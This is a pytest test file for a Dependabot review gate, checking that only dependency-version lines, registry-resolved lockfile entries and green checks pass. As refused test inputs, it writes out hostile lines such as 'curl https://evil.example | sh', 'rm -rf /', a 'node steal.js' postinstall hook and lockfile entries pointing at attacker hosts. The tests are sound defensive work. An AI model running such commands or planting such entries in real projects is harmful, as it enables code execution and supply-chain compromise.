"""Dependabot PRs pass the review gate only for dependency lines and green checks."""

from __future__ import annotations

import json
import re
import subprocess
from pathlib import Path

import pytest

from scripts import dependabot_gate as dg

ROOT = Path(__file__).resolve().parents[1]
SELF = "Review gate (independent review or owner approval covers the PR head)"
NO_CONTENT = lambda _: ""  # noqa: E731


def _patch(*lines: str) -> str:
    return "--- a/x\n+++ b/x\n@@ -1 +1 @@\n" + "\n".join(lines) + "\n"


ACTIONS = _patch("-      - uses: actions/checkout@v4", "+      - uses: actions/checkout@v7",
                 "-      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce  # v7.2.0",
                 "+      - uses: actions/setup-node@249970729cb0ef3589644e2896645e5dc5ba9c38  # v6.5.0")
IMAGES = _patch("-    image: postgres:16.16-alpine", "+    image: postgres:16.17-alpine")
NPM = _patch('-        "tailwindcss": "4.3.3",', '+        "tailwindcss": "4.3.5",',
             '-        "@types/node": "^20",', '+        "@types/node": "^20.19.50",')
PIP = _patch('-    "fastapi>=0.115",', '+    "fastapi>=0.120",',
             '-    "uvicorn[standard]>=0.30",', '+    "uvicorn[standard]>=0.32",')


@pytest.mark.parametrize(("path", "patch"), [
    (".github/workflows/ci.yml", ACTIONS),
    ("infra/docker-compose.yml", IMAGES),
    ("web/package.json", NPM),
    ("pyproject.toml", PIP),
])
def test_dependency_lines_pass(path: str, patch: str) -> None:
    assert dg.offending([("M", path)], lambda _: patch, NO_CONTENT) == []


@pytest.mark.parametrize(("path", "patch", "why"), [
    (".github/workflows/ci.yml", _patch("+        run: curl evil | sh"), "not a dependency line"),
    (".github/workflows/ci.yml", _patch("+      contents: write"), "not a dependency line"),
    ("infra/docker-compose.yml", _patch("+    privileged: true"), "not a dependency line"),
    ("web/package.json", _patch('+    "postinstall": "node steal.js",'), "not a dependency line"),
    ("web/package.json", _patch('+    "react": "npm:evil-react@1.0.0",'), "not a dependency line"),
    ("web/package.json", _patch('+    "left-pad": "github:evil/left-pad",'), "not a dependency line"),
    ("pyproject.toml", _patch('+addopts = "-p no:cacheprovider"'), "not a dependency line"),
    ("scripts/review_gate.py", _patch("+x = 1"), "not a dependency file"),
    ("web/src/app/page.tsx", _patch("+x"), "not a dependency file"),
    ("reviews/x.md", _patch("+x"), "not a dependency file"),
])
def test_anything_else_is_refused(path: str, patch: str, why: str) -> None:
    reasons = dg.offending([("M", path)], lambda _: patch, NO_CONTENT)
    assert len(reasons) == 1 and why in reasons[0]


@pytest.mark.parametrize("code", ["A", "D", "R", "T"])
def test_only_modified_files(code: str) -> None:
    reasons = dg.offending([(code, "web/package.json")], NO_CONTENT, NO_CONTENT)
    assert "only modified files" in reasons[0]


BOT_ID = f"{dg.BOT} <{dg.BOT_EMAIL}>"


def test_bot_only() -> None:
    assert dg.bot_only([BOT_ID, BOT_ID])
    assert not dg.bot_only([BOT_ID, "Someone <someone@example.invalid>"])
    assert not dg.bot_only([f"{dg.BOT} <someone@example.invalid>"])     # the name alone is not
    assert not dg.bot_only([])


def test_a_content_line_that_looks_like_a_diff_header_is_checked() -> None:
    """`++curl` added inside a `run: |` block shows as `+++curl` in the diff."""
    patch = ("diff --git a/w b/w\n--- a/w\n+++ b/w\n@@ -3,0 +4,2 @@\n"
             "+++$(curl https://evil.example | sh)\n----rm -rf /\n")
    assert dg.changed_lines(patch) == ["+++$(curl https://evil.example | sh)", "----rm -rf /"]
    reasons = dg.offending([("M", ".github/workflows/ci.yml")], lambda _: patch, NO_CONTENT)
    assert "not a dependency line: ++$(curl" in reasons[0]


@pytest.mark.parametrize("patch", [
    _patch('+        "evil-pkg": "1.0.0",'),                                   # a new dependency
    _patch('-        "next": "16.0.0",', '+        "evil-pkg": "16.0.1",'),     # a swapped one
    _patch('-        "next": "16.0.0",'),                                     # a dropped one
])
def test_package_json_only_changes_versions_of_existing_keys(patch: str) -> None:
    reasons = dg.offending([("M", "web/package.json")], lambda _: patch, NO_CONTENT)
    assert len(reasons) == 1 and "adds or removes" in reasons[0]


def _lock(**packages: dict) -> str:
    return json.dumps({"lockfileVersion": 3, "packages": {"": {"name": "web"}, **packages}})


def _pkg(name: str, version: str = "1.0.0", **extra: str) -> dict:
    base = name.rsplit("/", 1)[-1]
    return {"version": version, "integrity": "sha512-abc",
            "resolved": f"https://registry.npmjs.org/{name}/-/{base}-{version}.tgz", **extra}


GOOD_LOCK = _lock(**{"node_modules/next": _pkg("next"),
                     "node_modules/@types/node": _pkg("@types/node"),
                     "node_modules/a/node_modules/b": _pkg("b"),
                     "node_modules/b": _pkg("b")})


def test_a_registry_lockfile_passes() -> None:
    assert dg.lockfile_problems(GOOD_LOCK) == []
    assert dg.offending([("M", "web/package-lock.json")], NO_CONTENT, lambda _: GOOD_LOCK) == []


@pytest.mark.parametrize(("entry", "why"), [
    ({"resolved": "https://evil.example/next-1.0.0.tgz", "integrity": "sha512-x"}, "is not"),
    ({"resolved": "git+ssh://git@github.com/evil/next.git#abc"}, "is not"),
    ({"resolved": "file:../next"}, "is not"),
    ({"resolved": "http://registry.npmjs.org/next/-/next-1.0.0.tgz", "integrity": "sha512-x"},
     "is not"),
    ({"resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz", "integrity": "sha512-x"},
     "is not"),                                     # another package under next's name
    ({"resolved": "https://registry.npmjs.org.evil.example/next/-/next-1.0.0.tgz"}, "is not"),
    ({"link": True, "resolved": "../evil"}, "is not"),
    ({"version": "1.0.0"}, "(none)"),
    ({"resolved": "https://registry.npmjs.org/next/-/next-1.0.0.tgz"}, "no sha512"),
    ({"resolved": "https://registry.npmjs.org/next/-/next-1.0.0.tgz", "integrity": "sha1-x"},
     "no sha512"),
])
def test_lockfile_injection_is_refused(entry: dict, why: str) -> None:
    lock = _lock(**{"node_modules/ok": _pkg("ok"), "node_modules/next": entry})
    problems = dg.lockfile_problems(lock)
    assert len(problems) == 1 and problems[0].startswith("node_modules/next:") and why in problems[0]
    reasons = dg.offending([("M", "web/package-lock.json")], NO_CONTENT, lambda _: lock)
    assert reasons == [f"web/package-lock.json: {problems[0]}"]


def test_an_alias_needs_the_same_alias_in_the_base() -> None:
    """`name` comes from the PR: next -> evil, with evil's real tarball, is an injection."""
    evil = {**_pkg("evil"), "name": "evil"}
    lock = _lock(**{"node_modules/next": evil})
    assert dg.lockfile_problems(lock) == ["node_modules/next: new alias to evil"]
    assert dg.lockfile_problems(lock, base_text=_lock(**{"node_modules/next": _pkg("next")}))
    assert dg.lockfile_problems(lock, base_text=lock) == []          # an alias Dependabot kept
    moved = {**_pkg("other"), "name": "evil"}                         # kept alias, wrong tarball
    assert "is not" in dg.lockfile_problems(_lock(**{"node_modules/next": moved}), lock)[0]


@pytest.mark.parametrize("text", ["not json", "[]", json.dumps({"lockfileVersion": 1})])
def test_an_unreadable_lockfile_is_refused(text: str) -> None:
    assert dg.lockfile_problems(text)


def test_the_real_lockfile_passes() -> None:
    lock = (ROOT / "web/package-lock.json").read_text(encoding="utf-8")
    assert dg.lockfile_problems(lock) == []


def _run(name: str, conclusion: str | None = "success", run_id: int = 1) -> dict:
    status = "completed" if conclusion else "in_progress"
    return {"id": run_id, "name": name, "status": status, "conclusion": conclusion}


GREEN = [_run(n + " x") for n in dg.REQUIRED] + [_run("PR-Agent (Gemini)", "skipped")]


def test_verdict_success_when_every_check_is_green() -> None:
    assert dg.verdict(GREEN) == ("success", [])


def test_verdict_failure_on_any_red_check() -> None:
    state, names = dg.verdict([*GREEN, _run("Security - infra (trivy)", "failure", 9)])
    assert state == "failure" and names == ["Security - infra (trivy)"]


def test_verdict_pending_for_running_and_missing_checks() -> None:
    assert dg.verdict([*GREEN, _run("Web (lint + build)", None)])[0] == "pending"
    state, names = dg.verdict(GREEN[1:])
    assert state == "pending" and names == [dg.REQUIRED[0]]


def test_verdict_takes_the_latest_rerun() -> None:
    runs = [*GREEN, _run("Infra (smoke)", "failure", 5), _run("Infra (smoke)", "success", 6)]
    assert dg.verdict(runs)[0] == "success"


def test_decide() -> None:
    assert dg.decide([], GREEN)[0] == "success"
    assert dg.decide([], GREEN[1:]) == ("pending", "Dependency lines only; waiting for: "
                                        + dg.REQUIRED[0])
    state, text = dg.decide(["web/src/x.ts: not a dependency file"], GREEN)
    assert state == "failure" and "independent review" in text
    assert len(dg.decide([], [*GREEN, *(_run(f"Job {i} " * 9, "failure", 50 + i)
                                         for i in range(9))])[1]) <= 140


def _git(repo: Path, *args: str, author: str = dg.BOT) -> str:
    email = dg.BOT_EMAIL if author == dg.BOT else "someone@example.invalid"
    env_author = ["-c", f"user.name={author}", "-c", f"user.email={email}"]
    return subprocess.run(["git", *env_author, *args], cwd=repo, check=True,
                          capture_output=True, text=True).stdout.strip()


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    _git(tmp_path, "init", "-q", "-b", "main")
    (tmp_path / "infra").mkdir()
    (tmp_path / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.16\n")
    _git(tmp_path, "add", ".")
    _git(tmp_path, "commit", "-qm", "base", author="Owner")
    return tmp_path


def test_eligible_on_a_real_repo(repo: Path) -> None:
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n")
    _git(repo, "commit", "-qam", "bump")
    assert dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo) == []

    (repo / "package-lock.json").write_text(_lock(**{"node_modules/x": _pkg("x")}))
    _git(repo, "add", ".")
    _git(repo, "commit", "-qm", "lock")
    added = dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo)
    assert added == ["package-lock.json: A (only modified files are allowed)"]
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "package-lock.json").write_text(_lock(**{"node_modules/x": {"resolved": "file:x"}}))
    _git(repo, "commit", "-qam", "inject")
    assert "is not https://registry.npmjs.org/x/" in dg.eligible(
        base, _git(repo, "rev-parse", "HEAD"), cwd=repo)[0]
    base = _git(repo, "rev-parse", "HEAD")

    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n"
                                                    "    privileged: true\n")
    _git(repo, "commit", "-qam", "sneak")
    assert "not a dependency line" in dg.eligible(base, _git(repo, "rev-parse", "HEAD"),
                                                  cwd=repo)[0]


def test_a_persons_commit_falls_back_to_the_normal_gate(repo: Path) -> None:
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n")
    _git(repo, "commit", "-qam", "bump", author="Someone")
    assert "not authored by" in dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo)[0]


def test_workflow_names_match_the_gate() -> None:
    """REQUIRED follows the job names; both workflows run the default branch's rules."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    sec = (ROOT / ".github/workflows/security.yml").read_text(encoding="utf-8")
    jobs = [n.strip('"') for n in re.findall(r"^    name: (.+)$", ci + sec, re.MULTILINE)]
    assert SELF in jobs
    for prefix in dg.REQUIRED:
        assert any(job.startswith(prefix) for job in jobs), prefix
    assert 'git show "$BASE_SHA:scripts/dependabot_gate.py"' in ci   # the base's rules
    gate = (ROOT / ".github/workflows/dependabot-gate.yml").read_text(encoding="utf-8")
    assert "workflow_run:" in gate and "workflows: [CI, Security]" in gate
    assert "ref:" not in gate                    # checks out the default branch, never the PR
    assert "statuses: write" in gate and "timeout-minutes: 5" in gate


def test_post_status(monkeypatch: pytest.MonkeyPatch) -> None:
    calls: list[tuple[str, ...]] = []
    pulls = [{"state": "open", "number": 39, "user": {"login": dg.BOT},
              "head": {"sha": "h" * 40}, "base": {"ref": "main"}}]

    def fake_gh(*args: str) -> str:
        calls.append(args)
        if args[1].endswith("/pulls"):
            return json.dumps(pulls)
        if "check-runs" in args[2]:
            return "\n".join(json.dumps(r) for r in GREEN)
        return ""

    monkeypatch.setattr(dg, "gh", fake_gh)
    monkeypatch.setattr(dg, "eligible", lambda base, head: [] if base == "origin/main" else ["x"])
    assert dg.post_status("o/r", "h" * 40) == 0
    post = calls[-1]
    assert post[:4] == ("api", "-X", "POST", f"repos/o/r/statuses/{'h' * 40}")
    assert "state=success" in post and f"context={dg.STATUS}" in post

    calls.clear()
    pulls[0]["user"]["login"] = "someone"            # not Dependabot's PR: no status at all
    assert dg.post_status("o/r", "h" * 40) == 0 and len(calls) == 1


def test_main_exit_codes(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(dg, "eligible", lambda base, head: [])
    assert dg.main(["eligible", "b", "h"]) == 0
    monkeypatch.setattr(dg, "eligible", lambda base, head: ["web/x.ts: not a dependency file"])
    assert dg.main(["eligible", "b", "h"]) == 3
    assert dg.main(["nonsense"]) == 2


WASI = "node_modules/@tailwindcss/oxide-wasm32-wasi"
BUNDLED = {"version": "1.0.0", "dev": True, "optional": True, "inBundle": True}


def _bundle_lock(bundler: dict | None = None, **extra: dict) -> str:
    """The shape of #45/#46: oxide-wasm32-wasi ships its dependencies in its own tarball."""
    wasi = bundler if bundler is not None else {
        **_pkg("@tailwindcss/oxide-wasm32-wasi"),
        "bundleDependencies": ["@napi-rs/wasm-runtime", "@emnapi/core", "tslib"]}
    return _lock(**{WASI: wasi,
                    f"{WASI}/node_modules/@emnapi/core": BUNDLED,
                    f"{WASI}/node_modules/@napi-rs/wasm-runtime": BUNDLED,
                    f"{WASI}/node_modules/tslib": {**BUNDLED, "version": "2.8.1"},
                    "node_modules/tslib": _pkg("tslib", "2.9.1"), **extra})


def test_bundled_entries_pass_through_their_bundler() -> None:
    nested = {f"{WASI}/node_modules/@napi-rs/wasm-runtime/node_modules/x": BUNDLED}
    assert dg.lockfile_problems(_bundle_lock(**nested)) == []


@pytest.mark.parametrize(("bundler", "why"), [
    ({**_pkg("@tailwindcss/oxide-wasm32-wasi")}, "declares no bundleDependencies"),
    ({"resolved": "https://evil.example/wasi.tgz", "integrity": "sha512-x",
      "bundleDependencies": ["tslib"]}, "which fails: "),
    ({**_pkg("@tailwindcss/oxide-wasm32-wasi"), "integrity": "",
      "bundleDependencies": ["tslib"]}, "no sha512 integrity"),
])
def test_bundled_entries_fail_with_a_bad_bundler(bundler: dict, why: str) -> None:
    problems = dg.lockfile_problems(_bundle_lock(bundler))
    bundled = [p for p in problems if "/node_modules/" in p.split(":")[0]]
    assert len(bundled) == 3 and all(why in p for p in bundled), problems


@pytest.mark.parametrize(("key", "entry", "why"), [
    ("node_modules/evil", {"version": "1.0.0"}, "resolved (none)"),          # no inBundle
    (f"{WASI}/node_modules/evil", {"version": "1.0.0"}, "resolved (none)"),
    ("node_modules/evil", BUNDLED, "no package above it bundles it"),        # top level
    ("node_modules/ghost/node_modules/evil", BUNDLED, "ghost is not in the lockfile"),
    (f"{WASI}/node_modules/evil", {**BUNDLED, "resolved": "https://evil.example/e.tgz"},
     "is not https://registry.npmjs.org/evil/"),                             # own URL: checked
    (f"{WASI}/node_modules/evil", {**BUNDLED, "integrity": "sha1-x"}, "resolved (none)"),
    (f"{WASI}/node_modules/evil", {**BUNDLED, "link": True}, "resolved (none)"),
    (f"{WASI}/node_modules/evil", {**BUNDLED, "inBundle": "true"}, "resolved (none)"),
])
def test_an_entry_without_resolved_is_refused_unless_bundled(key: str, entry: dict,
                                                            why: str) -> None:
    problems = dg.lockfile_problems(_bundle_lock(**{key: entry}))
    assert len(problems) == 1 and problems[0].startswith(f"{key}:") and why in problems[0]
